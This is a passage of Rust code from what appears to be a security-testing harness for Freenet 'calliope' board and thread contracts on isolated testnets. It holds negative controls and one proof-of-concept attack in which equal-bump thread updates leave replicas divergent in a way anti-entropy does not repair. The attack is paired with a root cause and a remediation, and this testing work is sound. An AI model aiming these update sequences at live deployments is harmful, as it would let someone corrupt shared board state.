            "FDA-N-01 control holds: calliope_thread UpdateData::State merges like Delta — existing posts survive an empty-posts State update (2 posts kept), zero-signature removals are dropped (removals=0), a new valid post is unioned (3 posts), and a valid owner-signed removal removes p1 while keeping the tombstone; two replicas with the same params running State vs Delta produced byte-identical states at every step (instance {}).",
            s_inst.freenet_id
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven: control_holds,
        confidence: Confidence::High,
        severity: def.severity,
        title: if control_holds { def.name.clone() } else { format!("{} — CONTROL FAILED", def.name) },
        summary: format!(
            "Negative control on real calliope_thread.wasm: State with empty posts + zero-sig removal left both posts in place and dropped the tombstone (removals={}); a State post was unioned (3 posts); only the owner-signed removal removed p1; State-input and Delta-input replicas (same params, isolated networks) produced byte-identical states at every step (parity={parity_all}). The prior report's State-replacement lead is disproven.",
            zero_s_desc["removal_count"]
        ),
        root_cause: "Negative control / correction: the deployed calliope_thread.wasm treats UpdateData::State as a merge identical to UpdateData::Delta, verifying removal signatures and preserving existing posts. The earlier replacement claim was a reverse-engineering error.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "No remediation required for this control; keep regression coverage so a future thread build cannot silently reintroduce State-replacement or unchecked removals.".to_string(),
        target: format!("calliope_thread.wasm instance {} (State replica and isolated Delta replica)", s_inst.freenet_id),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &s_inst,
            json!({
                "delta_replica_instance": {"db_id": aux["inst_d"]["db_id"], "freenet_instance_id": aux["inst_d"]["freenet_id"], "testnet_id": aux["inst_d"]["testnet_id"]},
                "control_holds": control_holds,
                "zero_sig_state": {"posts": zero_s_desc["post_count"], "removals": zero_s_desc["removal_count"], "unchanged": zero_preserved},
                "new_post_via_state": add_s_desc["post_count"],
                "valid_owner_removal_via_state": {"removed_p1": p1_removed, "tombstone_kept": tombstone_kept},
                "parity": {"base": parity_base, "zero": parity_zero, "add": parity_add, "removal": parity_rem, "all_byte_identical": parity_all},
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(s_inst.db_id),
    })
}

// ===========================================================================
// FDA-C-04  calliope.board-equal-bump-order
// ===========================================================================

pub async fn attack_board_equal_bump(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let unique = calliope::unique_tag("eqbump");
    let params_hex = hex::encode(calliope::lab_board_params(&unique));
    let main_inst = fresh_instance(
        state,
        &env.testnet_id,
        BOARD_GENERAL,
        "equal-bump node A",
        params_hex.clone(),
        None,
    )
    .await?;
    let node_a = pick_node(ctx, &main_inst);
    let ws_a = main_inst.ws(node_a)?.to_string();
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let base = get_state_at(&main_inst, node_a).await?;
    let bv = calliope::decode_value(&base)?;
    let threads = board_part(&bv, "threads");
    let target = threads
        .first()
        .cloned()
        .ok_or_else(|| anyhow!("board state has no threads to target"))?;
    let mut tid = [0u8; 32];
    tid.copy_from_slice(&calliope::bytes_field(&target, "thread"));
    let base_bump = calliope::u64_field(&target, "bump");
    let base_title = target["title"].as_str().unwrap_or("").to_string();
    let bump = base_bump + 1;

    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "board state before equal-bump updates (both replicas)",
        base.clone(),
        json!({"description": calliope::describe_board(&base), "target_thread": hex::encode(tid), "target_base_bump": base_bump, "target_base_title": base_title}),
    ));

    let entry_a = calliope::thread_entry(&tid, &[0x0au8; 16], bump, 0, 1_700_000_000_001, "TITLE-A", "preview-A", None);
    let entry_b = calliope::thread_entry(&tid, &[0x0bu8; 16], bump, 0, 1_700_000_000_002, "TITLE-B", "preview-B", None);
    let delta_a = calliope::encode_value(&calliope::board_delta(vec![entry_a], vec![], vec![]))?;
    let delta_b = calliope::encode_value(&calliope::board_delta(vec![entry_b], vec![], vec![]))?;
    steps.push(format!(
        "Built two valid unauth thread entries for thread {} both raising bump {base_bump}->{bump}: A='TITLE-A'/preview-A and B='TITLE-B'/preview-B.",
        hex::encode(tid)
    ));

    // ---- Node A (main testnet): apply A then B ----
    let a1 = send_update(&main_inst, node_a, "delta", &delta_a, BIG_TIMEOUT).await?;
    let a2 = send_update(&main_inst, node_a, "delta", &delta_b, BIG_TIMEOUT).await?;
    let state_a = get_state_at(&main_inst, node_a).await?;
    let summary_a = calliope::board_summary_from_state(&state_a)?;
    let view_a = board_thread_view(&state_a, &tid);
    let summary_a_json = calliope::board_summary_json(&summary_a);
    observations.push(format!(
        "node A ({}): order A then B -> title={:?}, preview={:?}, state_hash={}, summary_len={} summary_hash={} (summary rebuilt by the faithful contract port; verified against real WASM)",
        ws_a,
        view_a["title"],
        view_a["preview"],
        blake3_hex(&state_a),
        summary_a.len(),
        blake3_hex(&summary_a)
    ));
    steps.push(format!(
        "Node A applied Delta(A) then Delta(B): thread title is '{}' (first writer wins on equal bump).",
        view_a["title"].as_str().unwrap_or("?")
    ));

    // ---- Node B (isolated auxiliary testnet, SAME params/instance): apply B then A ----
    let main_clone = main_inst.clone();
    let delta_a_c = delta_a.clone();
    let delta_b_c = delta_b.clone();
    let state_a_c = state_a.clone();
    let params_hex_c = params_hex.clone();
    let summary_a_c = summary_a.clone();
    let aux = with_aux_testnet(state, "loophole-equal-bump-aux", |aux| async move {
        let inst_b = fresh_instance(
            &state,
            &aux.id,
            BOARD_GENERAL,
            "equal-bump node B",
            params_hex_c,
            None,
        )
        .await?;
        let nb = 0usize;
        let b1 = send_update(&inst_b, nb, "delta", &delta_b_c, BIG_TIMEOUT).await?;
        let b2 = send_update(&inst_b, nb, "delta", &delta_a_c, BIG_TIMEOUT).await?;
        let state_b = get_state_at(&inst_b, nb).await?;
        let summary_b = calliope::board_summary_from_state(&state_b)?;
        // Faithful port of the contract's get_state_delta in both directions.
        let delta_b_vs_summary_a = calliope::board_delta_for_summary(&state_b, &summary_a_c)?;
        let delta_a_vs_summary_b = calliope::board_delta_for_summary(&state_a_c, &summary_b)?;
        // Full-state re-sync both ways: the contract merge is non-commutative on equal bump.
        let heal_b_reply = send_update(&inst_b, nb, "state", &state_a_c, BIG_TIMEOUT).await?;
        let state_b_after_heal = get_state_at(&inst_b, nb).await?;
        let heal_a_reply = send_update(&main_clone, node_a, "state", &state_b, BIG_TIMEOUT).await?;
        let state_a_after_heal = get_state_at(&main_clone, node_a).await?;
        Ok::<_, anyhow::Error>(json!({
            "inst_b": {"db_id": inst_b.db_id, "freenet_id": inst_b.freenet_id, "testnet_id": inst_b.testnet_id},
            "b1": response_payload(&b1),
            "b2": response_payload(&b2),
            "state_b_b64": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &state_b),
            "state_b": {"len": state_b.len(), "hash": blake3_hex(&state_b), "thread": board_thread_view(&state_b, &tid)},
            "summary_b_b64": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &summary_b),
            "summary_b": {"len": summary_b.len(), "hash": blake3_hex(&summary_b), "decoded": calliope::board_summary_json(&summary_b)},
            "summaries_identical": summary_a_c == summary_b,
            "delta_b_vs_summary_a": {"len": delta_b_vs_summary_a.len(), "hex": hex::encode(&delta_b_vs_summary_a)},
            "delta_a_vs_summary_b": {"len": delta_a_vs_summary_b.len(), "hex": hex::encode(&delta_a_vs_summary_b)},
            "heal_state_a_into_b": {"ok": heal_b_reply.is_update_ok(), "response": heal_b_reply.response, "error": heal_b_reply.error, "changed": state_b_after_heal != state_b},
            "heal_state_b_into_a": {"ok": heal_a_reply.is_update_ok(), "response": heal_a_reply.response, "error": heal_a_reply.error, "changed": state_a_after_heal != state_a_c},
            "state_b_after_heal_hash": blake3_hex(&state_b_after_heal),
            "state_a_after_heal_hash": blake3_hex(&state_a_after_heal),
            "state_b_after_heal": board_thread_view(&state_b_after_heal, &tid),
            "state_a_after_heal": board_thread_view(&state_a_after_heal, &tid),
        }))
    })
    .await?;

    let view_b = aux["state_b"]["thread"].clone();
    let summaries_identical = aux["summaries_identical"].as_bool().unwrap_or(false);
    let heal_b_changed = aux["heal_state_a_into_b"]["changed"].as_bool().unwrap_or(true);
    let heal_a_changed = aux["heal_state_b_into_a"]["changed"].as_bool().unwrap_or(true);
    let state_b_hash = aux["state_b"]["hash"].as_str().unwrap_or("").to_string();
    let state_a_hash = blake3_hex(&state_a);
    let states_differ = state_a_hash != state_b_hash;
    let title_a = view_a["title"].as_str().unwrap_or("").to_string();
    let title_b = view_b["title"].as_str().unwrap_or("").to_string();
    let summary_b_json = aux["summary_b"]["decoded"].clone();
    let bump_a = view_a["bump"].as_u64().unwrap_or(0);
    let bump_b = view_b["bump"].as_u64().unwrap_or(0);
    let empty_delta_hex = "a36774687265616473806872656d6f76616c73806470696e7380";
    let delta_b_vs_a_empty = aux["delta_b_vs_summary_a"]["hex"].as_str() == Some(empty_delta_hex);
    let delta_a_vs_b_empty = aux["delta_a_vs_summary_b"]["hex"].as_str() == Some(empty_delta_hex);

    observations.push(format!(
        "node B (isolated {}): order B then A -> title={title_b:?}, preview={:?}, bump={bump_b}, state_hash={state_b_hash}",
        aux["inst_b"]["freenet_id"].as_str().unwrap_or("?"),
        view_b["preview"]
    ));
    observations.push(format!(
        "summaries (faithful contract summarize_state): len={} vs {}, byte-identical={summaries_identical}; target id->bump present in both summaries={}",
        summary_a.len(),
        aux["summary_b"]["len"].as_u64().unwrap_or(0),
        summary_a_json["threads"]
            .as_array()
            .map(|a| a.iter().any(|t| t["thread"].as_str() == Some(hex::encode(tid).as_str()) && t["bump"].as_u64() == Some(bump)))
            .unwrap_or(false)
            && summary_b_json["threads"]
                .as_array()
                .map(|a| a.iter().any(|t| t["thread"].as_str() == Some(hex::encode(tid).as_str()) && t["bump"].as_u64() == Some(bump)))
                .unwrap_or(false)
    ));
    observations.push(format!(
        "get_state_delta port: state B vs summary A -> {} bytes (empty={delta_b_vs_a_empty}); state A vs summary B -> {} bytes (empty={delta_a_vs_b_empty}); both equal the canonical empty delta {empty_delta_hex}",
        aux["delta_b_vs_summary_a"]["len"].as_u64().unwrap_or(0),
        aux["delta_a_vs_summary_b"]["len"].as_u64().unwrap_or(0)
    ));
    observations.push(format!(
        "full-state heal: State(A) into B changed_state={heal_b_changed} (title {:?}); State(B) into A changed_state={heal_a_changed} (title {:?})",
        aux["state_b_after_heal"]["title"], aux["state_a_after_heal"]["title"]
    ));
    steps.push(format!(
        "Node B applied Delta(B) then Delta(A): thread title is '{title_b}'. States differ={states_differ} (A {state_a_hash} vs B {state_b_hash}) while the contract summaries are byte-identical={summaries_identical} (id->bump map only) and get_state_delta returns the empty delta in both directions={}.",
        delta_b_vs_a_empty && delta_a_vs_b_empty
    ));
    steps.push(format!(
        "Full-state re-sync both ways did not heal it: State(A) into B changed={heal_b_changed}, State(B) into A changed={heal_a_changed}; equal-bump merge is non-commutative and the summary is metadata-blind."
    ));

    // Evidence
    let state_b_bytes = base64::Engine::decode(
        &base64::engine::general_purpose::STANDARD,
        aux["state_b_b64"].as_str().unwrap_or(""),
    )
    .unwrap_or_default();
    let summary_b_bytes = base64::Engine::decode(
        &base64::engine::general_purpose::STANDARD,
        aux["summary_b_b64"].as_str().unwrap_or(""),
    )
    .unwrap_or_default();
    let state_b_desc = calliope::describe_board(&state_b_bytes);
    evidence.push(json_draft(
        EvidenceKind::Request,
        "equal-bump order updates, summaries and get_state_delta requests",
        &json!({
            "node_a": {"node": node_a, "ws_url": ws_a, "order": ["A", "B"], "delta_a_len": delta_a.len(), "delta_b_len": delta_b.len(), "delta_a_hash": blake3_hex(&delta_a), "delta_b_hash": blake3_hex(&delta_b)},
            "node_b": {"testnet_id": aux["inst_b"]["testnet_id"], "order": ["B", "A"]},
            "summary_source": "faithful port of calliope_board summarize_state, regression-pinned to the real WASM summary blake3 3058722e... for the real general board",
            "get_state_delta_port": "faithful port of calliope_board get_state_delta (membership by thread id / removed / pins)",
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "equal-bump update, summary and delta responses",
        &json!({
            "node_a_updates": {"a_then_b_first": response_payload(&a1), "a_then_b_second": response_payload(&a2)},
            "node_b_updates": {"b_then_a_first": aux["b1"], "b_then_a_second": aux["b2"]},
            "summary_a": {"len": summary_a.len(), "hash": blake3_hex(&summary_a), "decoded": summary_a_json},
            "summary_b": aux["summary_b"],
            "summaries_identical": summaries_identical,
            "delta_b_vs_summary_a": aux["delta_b_vs_summary_a"],
            "delta_a_vs_summary_b": aux["delta_a_vs_summary_b"],
            "empty_delta_hex": empty_delta_hex,
            "heal_state_a_into_b": aux["heal_state_a_into_b"],
            "heal_state_b_into_a": aux["heal_state_b_into_a"],
            "state_a_after_heal": aux["state_a_after_heal"],
            "state_b_after_heal": aux["state_b_after_heal"],
        }),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "board state after order A then B (node A)",
        state_a.clone(),
        json!({"description": calliope::describe_board(&state_a), "target_entry": view_a, "state_hash": state_a_hash}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "board state after order B then A (isolated node B)",
        state_b_bytes,
        json!({"description": state_b_desc, "target_entry": view_b, "state_hash": state_b_hash}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::Artifact,
        "board summary A (CBOR, id->bump only) identical for both divergent states",
        summary_a.clone(),
        json!({"len": summary_a.len(), "hash": blake3_hex(&summary_a), "decoded": summary_a_json}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::Artifact,
        "board summary B (CBOR, byte-identical to summary A)",
        summary_b_bytes,
        json!({"len": aux["summary_b"]["len"], "hash": aux["summary_b"]["hash"], "decoded": summary_b_json}),
    ));

    let proven = a1.is_update_ok()
        && a2.is_update_ok()
        && states_differ
        && title_a == "TITLE-A"
        && title_b == "TITLE-B"
        && summaries_identical
        && summary_a.len() == 3190
        && bump_a == bump
        && bump_b == bump
        && delta_b_vs_a_empty
        && delta_a_vs_b_empty
        && !heal_b_changed
        && !heal_a_changed;
    if proven {
        facts.push(format!(
            "FDA-C-04: equal-bump thread updates are non-commutative: A-then-B node shows title '{title_a}', B-then-A node shows title '{title_b}' for the same thread {} at bump {bump} (states {state_a_hash} vs {state_b_hash}).",
            hex::encode(tid)
        ));
        facts.push(format!(
            "FDA-C-04: both replicas' contract summaries are byte-identical ({} bytes, blake3 {}) encoding only thread id->bump (+removed/pins/horizon); get_state_delta returns the 26-byte empty delta in both directions, and full-state re-sync in both directions left each replica's title unchanged.",
            summary_a.len(),
            blake3_hex(&summary_a)
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "Two replicas of real calliope_board.wasm applied equal-bump threads in opposite orders: A-then-B holds '{title_a}', B-then-A holds '{title_b}' (bump {bump}); their contract summaries are byte-identical={summaries_identical} (id->bump only), get_state_delta returns empty in both directions={}, and full-state re-sync is a no-op (heal changed: A->B={heal_b_changed}, B->A={heal_a_changed}).",
            delta_b_vs_a_empty && delta_a_vs_b_empty
        ),
        root_cause: "For an existing thread the board replaces metadata only when incoming bump > stored bump and max-joins replies, so equal-bump updates keep whichever arrived first (non-commutative). summarize_state maps only thread id -> bump (+ removed/pins/horizon) and get_state_delta compares id membership only, so the divergence is invisible to anti-entropy; even a full-state resync merges through the same rule.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Make metadata join commutative/associative: include a signed/logical version and deterministic tie-breaker (e.g. bump, created_ms, nonce, hash) in the merge, and include a metadata digest in summarize_state/delta so differing metadata is re-sent and heals.".to_string(),
        target: format!(
            "calliope_board.wasm instances {} (node A) and {} (isolated node B)",
            main_inst.freenet_id,
            aux["inst_b"]["freenet_id"].as_str().unwrap_or("?")
        ),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &main_inst,
            json!({
                "node": node_a,
                "target_thread": hex::encode(tid),
                "base_bump": base_bump,
                "equal_bump": bump,
                "node_a": {"order": ["A", "B"], "title": title_a, "preview": view_a["preview"], "state_hash": state_a_hash},
                "node_b": {"order": ["B", "A"], "title": title_b, "preview": view_b["preview"], "state_hash": state_b_hash, "testnet_id": aux["inst_b"]["testnet_id"], "db_id": aux["inst_b"]["db_id"]},
                "states_differ": states_differ,
                "summaries_identical": summaries_identical,
                "summary_a": {"len": summary_a.len(), "hash": blake3_hex(&summary_a)},
                "summary_b": {"len": aux["summary_b"]["len"], "hash": aux["summary_b"]["hash"]},
                "get_state_delta": {"b_vs_summary_a": aux["delta_b_vs_summary_a"], "a_vs_summary_b": aux["delta_a_vs_summary_b"], "empty_delta_hex": empty_delta_hex, "both_empty": delta_b_vs_a_empty && delta_a_vs_b_empty},
                "heal_state_a_into_b": aux["heal_state_a_into_b"],
                "heal_state_b_into_a": aux["heal_state_b_into_a"],
                "summary_note": "The installed freenet binary's UpdateResponse.summary relabels the full state; summaries here are rebuilt with the faithful contract port pinned to the real WASM hash 3058722e...",
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(main_inst.db_id),
    })
}

// ===========================================================================
// FDA-N-03  control.thread-update-seq
// ===========================================================================

pub async fn control_thread_update_seq(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let (inst, fresh) = thread_ctx(state, &env, ctx, THREAD_LAB, "thread-seq-ctrl", None).await?;
    let node = pick_node(ctx, &inst);
    let ws0 = inst.ws(node)?.to_string();
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    // Give the existing thread two normal posts.
    let p1 = calliope::post(1, "post one", "u", 1, &[1u8; 8], 1_000);
    let p2 = calliope::post(2, "post two", "u", 1, &[2u8; 8], 2_000);
    let add = calliope::encode_value(&calliope::thread_delta(vec![p1, p2], vec![]))?;
    let add_reply = send_update(&inst, node, "delta", &add, BIG_TIMEOUT).await?;
    let base = get_state_at(&inst, node).await?;
    let base_desc = calliope::describe_thread(&base);
    let base_max = base_desc["max_seq"].as_u64().unwrap_or(0);
    let base_count = base_desc["post_count"].as_u64().unwrap_or(0);
    observations.push(format!(
        "existing thread: {base_count} posts, max_seq={base_max}, add_ok={}",
        add_reply.is_update_ok()
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "thread state before update with seq=2^32",
        base.clone(),
        json!({"description": base_desc}),
    ));

    let ceiling = 1u64 << 32;
    let p_state = calliope::post(ceiling, "seq 2^32 via State", "attacker", 1, &[0x66u8; 8], 5_000);
    let p_delta = calliope::post(ceiling, "seq 2^32 via Delta", "attacker", 1, &[0x77u8; 8], 6_000);
    let state_bytes = calliope::encode_value(&calliope::thread_delta(vec![p_state], vec![]))?;
    let delta_bytes = calliope::encode_value(&calliope::thread_delta(vec![p_delta], vec![]))?;
    let r_state = send_update(&inst, node, "state", &state_bytes, BIG_TIMEOUT).await?;
    let after_state = get_state_at(&inst, node).await?;
    let state_unchanged = after_state == base;
    observations.push(format!(
        "UpdateData::State with post seq=2^32: update_ok={}, state_unchanged={state_unchanged}",
        r_state.is_update_ok()
    ));
    let r_delta = send_update(&inst, node, "delta", &delta_bytes, BIG_TIMEOUT).await?;
    let after_delta = get_state_at(&inst, node).await?;
    let delta_unchanged = after_delta == base;
    observations.push(format!(
        "UpdateData::Delta with post seq=2^32: update_ok={}, state_unchanged={delta_unchanged}",
        r_delta.is_update_ok()
    ));
    steps.push(format!(
        "On an existing thread (max_seq={base_max}) sent a State and a Delta carrying a valid post at seq=2^32: both returned Ok but the state stayed unchanged={} (filtered by min(max_seq+256, 2^32)); existing posts preserved.",
        state_unchanged && delta_unchanged
    ));

    evidence.push(json_draft(
        EvidenceKind::Request,
        "seq=2^32 update attempts on existing thread",
        &json!({
            "node": node,
            "ws_url": ws0,
            "state_request": request_payload("UpdateData::State", node, &ws0, &inst.freenet_id, &inst.params_hex, Some(&state_bytes), json!({"post_seq": ceiling})),
            "delta_request": request_payload("UpdateData::Delta", node, &ws0, &inst.freenet_id, &inst.params_hex, Some(&delta_bytes), json!({"post_seq": ceiling})),
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "seq=2^32 update responses",
        &json!({
            "state": response_payload(&r_state),
            "delta": response_payload(&r_delta),
            "state_unchanged": state_unchanged,
            "delta_unchanged": delta_unchanged,
        }),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "thread state after seq=2^32 update attempts",
        after_delta.clone(),
        json!({"description": calliope::describe_thread(&after_delta)}),
    ));

    let control_holds = r_state.is_update_ok() && r_delta.is_update_ok() && state_unchanged && delta_unchanged && base_count == 2;
    if control_holds {
        facts.push(format!(
            "FDA-N-03 control holds: on an existing calliope_thread (max_seq={base_max}) a State or Delta carrying seq=2^32 returned Ok but was filtered; the state and its {base_count} posts were unchanged. The seq=2^32 freeze requires a fresh first PUT (FDA-C-07)."
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven: control_holds,
        confidence: Confidence::High,
        severity: def.severity,
        title: if control_holds { def.name.clone() } else { format!("{} — CONTROL FAILED", def.name) },
        summary: format!(
            "Negative control on real calliope_thread.wasm: on an existing thread (max_seq={base_max}) a State update and a Delta update each carrying a valid post at seq=2^32 returned Ok with the state unchanged (State unchanged={state_unchanged}, Delta unchanged={delta_unchanged}); existing posts survived. The old claim that update State can install seq=2^32 is disproven; only a fresh first PUT with that seq freezes the thread (FDA-C-07)."
        ),
        root_cause: "Negative control / correction: both update paths filter incoming posts with seq > min(current_max_seq+256, 2^32), so a seq=2^32 post is silently dropped on an existing thread. validate_state has no such filter on a fresh full state, which is the only path that installs it.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "No remediation required for this control; retain the delta ceiling filter. Keep the fresh-install genesis validation fix from FDA-C-07.".to_string(),
        target: format!("calliope_thread.wasm instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &inst,
            json!({
                "fresh_instance": fresh,
                "node": node,
                "base_max_seq": base_max,
                "seq": ceiling,
                "state_update_ok": r_state.is_update_ok(),
                "delta_update_ok": r_delta.is_update_ok(),
                "state_unchanged": state_unchanged,
                "delta_unchanged": delta_unchanged,
                "control_holds": control_holds,
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

// ===========================================================================
// FDA-N-02  control.board-pin-join
// ===========================================================================

pub async fn control_board_pin_join(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let (inst, fresh) = board_ctx(state, &env, ctx, BOARD_LAB, "pin-join", None).await?;
    let node = pick_node(ctx, &inst);
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    // Add a thread to pin.
    let tid = [0x55u8; 32];
    let add = calliope::encode_value(&calliope::board_delta(
        vec![calliope::thread_entry(&tid, &[0x00u8; 16], 1, 0, 1_000, "pinned thread", "", None)],
        vec![],
        vec![],
    ))?;
    let add_reply = send_update(&inst, node, "delta", &add, BIG_TIMEOUT).await?;
    let base = get_state_at(&inst, node).await?;
    steps.push(format!(
        "Added one thread {} and verified the board starts with no pins (update_ok={}).",
        hex::encode(tid),
        add_reply.is_update_ok()
    ));

    let owner = crate::keys::LAB_OWNER_LABEL;
    let mk_pin_delta = |pinned: bool, at: u64| -> Result<Vec<u8>> {
        let sig = calliope::sign_board_pin(owner, &inst.params, &tid, pinned, at);
        let p = calliope::pin(&tid, pinned, at, &sig);
        Ok(calliope::encode_value(&calliope::board_delta(vec![], vec![], vec![p]))?)
    };
    let pins_of = |state_bytes: &[u8]| -> Vec<(bool, u64)> {
        calliope::decode_value(state_bytes)
            .ok()
            .map(|v| {
                board_part(&v, "pins")
                    .iter()
                    .map(|p| {
                        (
                            p.get("pinned").and_then(Value::as_bool).unwrap_or(false),
                            calliope::u64_field(p, "at_ms"),
                        )
                    })
                    .collect()
            })
            .unwrap_or_default()
    };

    // Apply pin(true,1000), pin(false,2000), then replay pin(true,1000).
    let mut seq_states = Vec::new();
    let mut cur = base.clone();
    for (pinned, at, label) in [(true, 1000u64, "pin(true,1000)"), (false, 2000, "pin(false,2000)"), (true, 1000, "replay pin(true,1000)")] {
        let delta = mk_pin_delta(pinned, at)?;
        let r = send_update(&inst, node, "delta", &delta, BIG_TIMEOUT).await?;
        cur = get_state_at(&inst, node).await?;
        let pins = pins_of(&cur);
        observations.push(format!("{label}: update_ok={}, pins={pins:?}", r.is_update_ok()));
        seq_states.push(json!({"step": label, "update_ok": r.is_update_ok(), "pins": pins, "state_hash": blake3_hex(&cur)}));
    }
    let replay_pins = pins_of(&cur);
    let replay_ignored = replay_pins == vec![(false, 2000)];

    // Older opposite pin after a newer one is also ignored.
    let delta_old = mk_pin_delta(true, 1999)?;
    let old_reply = send_update(&inst, node, "delta", &delta_old, BIG_TIMEOUT).await?;
    let cur_old = get_state_at(&inst, node).await?;
    let old_pins = pins_of(&cur_old);
    let older_rejected = old_pins == vec![(false, 2000)];

    // Equal at_ms resolves to pinned=true in both orders (commutative max-join on (at_ms, pinned)).
    let mut eq_results = Vec::new();
    for (first, second) in [(false, true), (true, false)] {
        // Reset state to the post-add base (no pins) by using a fresh pin state: we cannot
        // remove pins, so use a second fresh instance with the same target thread for the
        // opposite order.
        let params_hex = hex::encode(calliope::lab_board_params(&calliope::unique_tag("pin-eq")));
        let inst2 = fresh_instance(state, &env.testnet_id, BOARD_LAB, "board pin equal-at_ms order", params_hex, None).await?;
        let n2 = pick_node(ctx, &inst2);
        let add2 = calliope::encode_value(&calliope::board_delta(
            vec![calliope::thread_entry(&tid, &[0x00u8; 16], 1, 0, 1_000, "pinned thread", "", None)],
            vec![],
            vec![],
        ))?;
        let _ = send_update(&inst2, n2, "delta", &add2, BIG_TIMEOUT).await?;
        for pinned in [first, second] {
            let sig = calliope::sign_board_pin(owner, &inst2.params, &tid, pinned, 500);
            let p = calliope::pin(&tid, pinned, 500, &sig);
            let d = calliope::encode_value(&calliope::board_delta(vec![], vec![], vec![p]))?;
            let _ = send_update(&inst2, n2, "delta", &d, BIG_TIMEOUT).await?;
        }
        let st = get_state_at(&inst2, n2).await?;
        eq_results.push(json!({"order": [first, second], "at_ms": 500, "pins": pins_of(&st)}));
    }
    let eq_commutative = eq_results.iter().all(|r| r["pins"] == json!([[true, 500]]));

    // Control: an unsigned (zero-sig) pin sent via Delta is dropped.
    let bad = calliope::pin(&tid, true, 9_999, &calliope::b64(0));
    let bad_delta = calliope::encode_value(&calliope::board_delta(vec![], vec![], vec![bad]))?;
    let bad_reply = send_update(&inst, node, "delta", &bad_delta, BIG_TIMEOUT).await?;
    let cur_bad = get_state_at(&inst, node).await.unwrap_or_default();
    let zero_sig_dropped = pins_of(&cur_bad) == vec![(false, 2000)];
    observations.push(format!(
        "older pin(true,1999) after pin(false,2000): update_ok={}, pins={old_pins:?}, rejected={older_rejected}",
        old_reply.is_update_ok()
    ));
    observations.push(format!(
        "equal at_ms=500 max-join: orders {eq_results:?}, commutative_to_true={eq_commutative}"
    ));
    observations.push(format!(
        "zero-sig pin via Delta: update_ok={}, dropped={zero_sig_dropped}",
        bad_reply.is_update_ok()
    ));

    steps.push(format!(
        "Applied owner-signed pin(true,1000) -> pin(false,2000) -> replay pin(true,1000): final pins={replay_pins:?}; old replay ignored={replay_ignored}."
    ));
    steps.push(format!(
        "Applied an older pin(true,1999) after pin(false,2000): rejected={older_rejected}; equal at_ms=500 resolves to pinned=true in both orders={eq_commutative}; zero-sig pin dropped via Delta={zero_sig_dropped}."
    ));

    evidence.push(json_draft(
        EvidenceKind::Response,
        "pin join sequence and controls",
        &json!({
            "sequence": seq_states,
            "older_pin": {"update_ok": old_reply.is_update_ok(), "response": old_reply.response, "pins": old_pins, "rejected": older_rejected},
            "equal_at_ms_orders": eq_results,
            "zero_sig_pin": {"update_ok": bad_reply.is_update_ok(), "response": bad_reply.response, "pins": pins_of(&cur_bad), "dropped": zero_sig_dropped},
        }),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "board state after pin replay attempts (newer pin kept)",
        cur.clone(),
        json!({"description": calliope::describe_board(&cur), "node": node}),
    ));

    let control_holds = replay_ignored && older_rejected && eq_commutative && zero_sig_dropped && add_reply.is_update_ok();
    if control_holds {
        facts.push(format!(
            "FDA-N-02 control holds: board pin merge is a commutative max-join on (at_ms, pinned) — replaying pin(true,1000) after pin(false,2000) kept (false,2000); an older pin(true,1999) was ignored; equal at_ms=500 resolved to pinned=true in both orders; unsigned pins are dropped via Delta (instance {}).",
            inst.freenet_id
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven: control_holds,
        confidence: Confidence::High,
        severity: def.severity,
        title: if control_holds { def.name.clone() } else { format!("{} — CONTROL FAILED", def.name) },
        summary: format!(
            "Negative control on real calliope_board.wasm: pin replay is NOT possible. After pin(true,1000) then pin(false,2000), replaying pin(true,1000) left pins={replay_pins:?} (ignored={replay_ignored}); older pin(true,1999) was rejected={older_rejected}; equal at_ms=500 max-joined to pinned=true in both orders={eq_commutative}; unsigned pins are dropped via Delta={zero_sig_dropped}."
        ),
        root_cause: "Negative control / correction: board pin merge compares (at_ms, pinned) and keeps the maximum, so an older signed pin cannot overwrite a newer decision; equal timestamps resolve to pinned=true in both orders. The earlier 'pin upsert ignores at_ms' claim was a reverse-engineering error.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "No remediation required for this control; pin merge is commutative. Keep regression coverage for equal-at_ms semantics and signature verification on the Delta path.".to_string(),
